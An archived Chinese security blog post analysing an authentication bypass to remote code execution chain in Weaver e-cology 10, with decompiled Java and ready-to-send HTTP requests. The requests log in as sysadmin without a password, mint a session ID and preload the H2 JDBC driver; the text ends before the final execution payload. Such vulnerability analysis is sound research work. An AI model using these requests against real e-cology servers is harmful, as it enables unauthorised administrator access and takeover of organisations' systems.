---
title: 浅析泛微ec10权限绕过到命令执行
author: Y4tacker
blog_name: Y4tacker:Hacking The World!
blog_url: https://y4tacker.github.io/
source_url: https://y4tacker.github.io/2024/08/20/year/2024/8/%E6%B3%9B%E5%BE%AEec10%E6%9D%83%E9%99%90%E7%BB%95%E8%BF%87%E5%88%B0%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C
published_at: '2024-08-20'
archived_at: '2027-01-02'
category: 01-web-security
tags:
- Java
- Ecology
summary: 分析首先是接口/papi/passport/rest/appThirdLogin 1234567891011@RequestMapping( value = {"/appThirdLogin"}, method = {RequestMethod.POST},
  params = {"username&q
license: 版权归原作者所有
content_hash: sha256:157c1e6df712eeb381af7387e736b6767d9a9a5f9d62dc939d939cc320a21888
---

> **原文标题**：浅析泛微ec10权限绕过到命令执行
> **作者 / 博客**：Y4tacker（[Y4tacker:Hacking The World!](https://y4tacker.github.io/)）
> **原文链接**：<https://y4tacker.github.io/2024/08/20/year/2024/8/%E6%B3%9B%E5%BE%AEec10%E6%9D%83%E9%99%90%E7%BB%95%E8%BF%87%E5%88%B0%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C>
> **发布日期**：2024-08-20 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 分析

首先是接口`/papi/passport/rest/appThirdLogin`

```java
@RequestMapping(
    value = {"/appThirdLogin"},
    method = {RequestMethod.POST},
    params = {"username", "service", "ip"},
    produces = {"application/json; charset=UTF-8"}
)
public Map<String, String> appThirdLogin(HttpServletRequest request, HttpServletResponse response, final String username, String service, final String ip) {
    String loginType = request.getParameter("loginType");
    String tgtId = SecurityCasUtils.getCookie(request, "ETEAMS_TGC");
    return this.restLoginService.appThirdLogin(loginType, tgtId, response, username, service, ip, "zh_CN");
}
```

通过接口生成ticket的过程中，当没有ticket时，当传入username后，在函数逻辑中，首先为credential设置了noPassword属性

![image-20240820224632691](./images/01.webp)

接下来在创建ticket前会先处理认证

```java
// com.weaver.passport.casserver.ticket.CasLoginTicketServiceImpl

  public Authentication authenticate(WeaverUsernamePasswordCredential credential, CasLoginEnum casLoginEnum) throws PassportNoTenantException {
      AuthenticationBuilder builder = this.authenticateInternal(credential, casLoginEnum);
      return builder.build();
  }
public String createTicketGrantingTicket(WeaverUsernamePasswordCredential credential, CasLoginEnum casLoginEnum) throws PassportNoTenantException {
      this.basicLicenseControl.checkLicense();
      Authentication authentication = this.authenticate(credential, casLoginEnum);
      TicketGrantingTicket ticketGrantingTicket = new TicketGrantingTicketImpl(this.ticketGrantingTicketUniqueTicketIdGenerator.getNewTicketId("TGT"), authentication, this.ticketGrantingTicketExpirationPolicy);
      String tgtId = ticketGrantingTicket.getId();
      this.getTicketRegistry(casLoginEnum).addTicket(ticketGrantingTicket);
      return tgtId;
  }
```

可以看到，由于之前设置了noPassword属性,`credential.getNoPassword() != null && credential.getNoPassword()`一定为true，如果`CasLoginEnum.notCheckPassword(casLoginEnum)`也为true，则不需要密码即可完成认证

![image-20240820225027645](./images/02.webp)

可以看到仅需其一即可，

```java
// com.weaver.passport.enums.CasLoginEnum

public static boolean notCheckPassword(CasLoginEnum loginEnum) {
  return loginEnum == PC_QRCODE || loginEnum == THIRD || loginEnum == PC_LDAP || loginEnum == PC_WECHAT || loginEnum == PC_WEIBO || loginEnum == PC_QQ || loginEnum == APP_WEIBO || loginEnum == APP_QQ || loginEnum == APP_WECHAT || loginEnum == APP_APPLE;
}
```

因此第一步获取ticket的Payload并不难理解

```http
POST /papi/passport/rest/appThirdLogin?username=sysadmin&service=1&ip=1&loginType=third HTTP/1.1
Host:
Accept-Encoding: gzip, deflate, br
Accept: */*
Accept-Language: en-US;q=0.9,en;q=0.8
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/127.0.6533.100 Safari/537.36
Content-Type: application/x-www-form-urlencoded
```

接下来在获取到了`serviceTicketId`后,通过`generateEteamsId`接口我们便能得到`EteamsId`，这里的流程其实比较复杂，简单从英文看看逻辑即可

```java
// com.weaver.passport.controller.PassportLoginController
@RequestMapping(
    value = {"/generateEteamsId"},
    method = {RequestMethod.POST}
)
@ResponseBody
public WeaResult<String> generateEteamsId(@RequestParam String stTicket, @RequestParam(required = false) String service, HttpServletRequest request) {
    logger.info("############# generateEteamsId [stTicket]{}", stTicket, service);
    String eteamsId = this.passportEteamsIdService.generateEteamsIdBySt(stTicket, service, (String)null, request);
    logger.info("############# generateEteamsId [stTicket]{} [eteamsId]{}", stTicket, eteamsId);
    return WeaResult.success(eteamsId);
}

// com.weaver.passport.service.eteamsid.PassportEteamsIdServiceImpl
public String generateEteamsIdBySt(String stTicket, String service, String ip, HttpServletRequest request) {
    try {
        if (StringUtils.isEmpty(service)) {
            service = this.hostUtil.getRealWebHost();
        }

        logger.info("############# generateEteamsIdBySt [st]{} [service]{}", stTicket, service);
        Assertion assertion = this.validateSt(stTicket, service);
        TeamsUserDetails teamsUserDetails = (TeamsUserDetails)this.userDetailsService.loadUserDetails(assertion);
        String tokenId = SecurityCasUtils.generateTokenId(stTicket, teamsUserDetails.findLoginType());
        List<GrantedAuthority> authorities = (List)teamsUserDetails.getAuthorities();
        CasAuthenticationToken cat = new CasAuthenticationToken("eteams432534gfdg", teamsUserDetails, stTicket, authorities, teamsUserDetails, assertion);
        SecurityContext context = SecurityContextHolder.getContext();
        context.setAuthentication(cat);
        this.securityContextCache.put(tokenId, context);
        ClientInfo clientInfo = new ClientInfo();
        if (request != null) {
            ClientInfo.obtainClient(request);
            this.setIpCache(IpUtil.getRemoteHost(request), teamsUserDetails.getUser().getEmployeeId());
        }

        if (!StringUtils.isEmpty(ip)) {
            this.setIpCache(ip, teamsUserDetails.getUser().getEmployeeId());
        }

        this.remoteBasicCommonService.postLoginSuccess(teamsUserDetails.getTenant(), teamsUserDetails.getUser().getEmployeeId(), clientInfo, new Date());
        return tokenId;
    } catch (Exception var12) {
        Exception e = var12;
        logger.error("########## generateEteamsIdBySt error...[st]{} [service]{}", new Object[]{stTicket, service, e});
        return null;
    }
}
```

```http
POST /papi/passport/login/generateEteamsId?stTicket=xxxxx HTTP/1.1
Host:
Accept-Encoding: gzip, deflate, br
Accept: */*
Accept-Language: en-US;q=0.9,en;q=0.8
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/127.0.6533.100 Safari/537.36
Cache-Control: max-age=0
Content-Type: application/x-www-form-urlencoded
```

之后在有了`ETEAMSID`之后，我们即可完成后台rce，接口在`/api/dw/connSetting/testConnByBasePassword`，注意这里的`publicPermission = true`，说明是低权限，不需要admin用户，经过测试这里也和登录校验无关

```java
// com.weaver.dw.datamodel.controller.DataConnController
@RequestMapping({"/testConnByBasePassword"})
@WeaPermission(
    publicPermission = true
)
public WareResult testConnByBasePassword(@RequestBody DataSetConn conn, Employee employee) {
    conn.setDbPassword(SqlValidateUtil.base64ToString(conn.getDbPassword()));
    return this.testConn(conn, employee);
}
```

在之后jdbc链接时有个小细节，首先会根据传入的getDbType参数选择对应驱动，这里很多jdbc都可以尝试打一下种类挺齐全，但`getDbDriverByType`中唯独没有h2，在连接失败后，会尝试使用`DriverManager.getConnection`建立连接，但由于dbDriver固定写死了在`getDbDriverByType`中，因此我们需要找一个能任意控制初始化的`Class.forName`

```java
// com.weaver.dw.datamodel.service.conn.impl.DataConnServiceImpl
public Connection getConnection(DataSetConn dataSetConn, Employee employee) {
    Connection conn = null;
    String dbDriver = this.getDbDriverByType(dataSetConn.getDbType());

    try {
        dataSetConn.setDbUrl(this.getConnUrl(dataSetConn));
        dataSetConn.setDbDriver(dbDriver);
        conn = DynamicDataSourcePoolFactory.getInstance().getConnection(dataSetConn);
        if (conn == null || !conn.isValid(10)) {
            Class.forName(dbDriver).newInstance();
            conn = DriverManager.getConnection(this.getConnUrl(dataSetConn), dataSetConn.getDbUsername(), dataSetConn.getDbPassword());
        }

        return conn;
    } catch (ClassNotFoundException var6) {
        ClassNotFoundException e = var6;
        log.error("ClassNotFoundException", e);
        return null;
    } catch (SQLException var7) {
        SQLException e = var7;
        log.error("SQLException", e);
        throw new AppException(this.labelDataService.getLabel(56517L, employee.getId(), employee.getTenantKey()));
    } catch (InstantiationException var8) {
        InstantiationException e = var8;
        log.error("InstantiationException", e);
        throw new AppException(this.labelDataService.getLabel(56517L, employee.getId(), employee.getTenantKey()));
    } catch (IllegalAccessException var9) {
        IllegalAccessException e = var9;
        log.error("IllegalAccessException", e);
        throw new AppException(this.labelDataService.getLabel(56517L, employee.getId(), employee.getTenantKey()));
    }
}

public String getDbDriverByType(String dbType) {
    switch (dbType.toLowerCase()) {
        case "mysql5":
            return "com.mysql.jdbc.Driver";
        case "mysql":
        case "mysql8":
            return "com.mysql.cj.jdbc.Driver";
        case "oracle":
            return "oracle.jdbc.driver.OracleDriver";
        case "tidb":
            return "com.mysql.cj.jdbc.Driver";
        case "sqlserver2000":
            return "net.sourceforge.jtds.jdbc.Driver";
        case "sqlserver":
        case "sqlserver2005":
        case "sqlserver2008":
        case "sqlserver2014":
            return "com.microsoft.sqlserver.jdbc.SQLServerDriver";
        case "kingbase":
            return "com.kingbase8.Driver";
        case "dameng":
            return "dm.jdbc.driver.DmDriver";
        case "shentong":
            return "com.oscar.Driver";
        case "postgresql":
            return "org.postgresql.Driver";
        case "db2":
            return "com.ibm.db2.jcc.DB2Driver";
        case "sybase":
            return "com.sybase.jdbc2.jdbc.SybDriver";
        case "informix":
            return "com.informix.jdbc.IfxDriver";
        case "sap hana":
            return "com.sap.db.jdbc.Driver";
        case "gbase":
            return "com.gbase.jdbc.Driver";
        case "gaussdb":
            return "com.huawei.gauss.jdbc.ZenithDriver";
        case "opengauss":
            return "com.huawei.gauss200.jdbc.Driver";
        case "highgo db":
            return "com.highgo.jdbc.Driver";
        default:
            return "";
    }
}
```

在`/api/bs/iaauthclient/base/save`中恰好就有，恰好是我们可控的

![image-20240820231552372](./images/03.webp)

因此在做jdbc打h2前需要先访问，初始化h2的驱动(当然较老版本里没有h2驱动，因此也可以试试直接打db2之类的，只是可惜db2-jndi需要出网)

```http
POST /api/bs/iaauthclient/base/save HTTP/1.1
Host:
Accept-Language: en-US;q=0.9,en;q=0.8
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/127.0.6533.100 Safari/537.36
Content-Type: application/json

{"isUse":1,"auth_type":"custom",
"iaAuthclientCustomDTO":{"ruleClass":"org.h2.Driver"}}
```
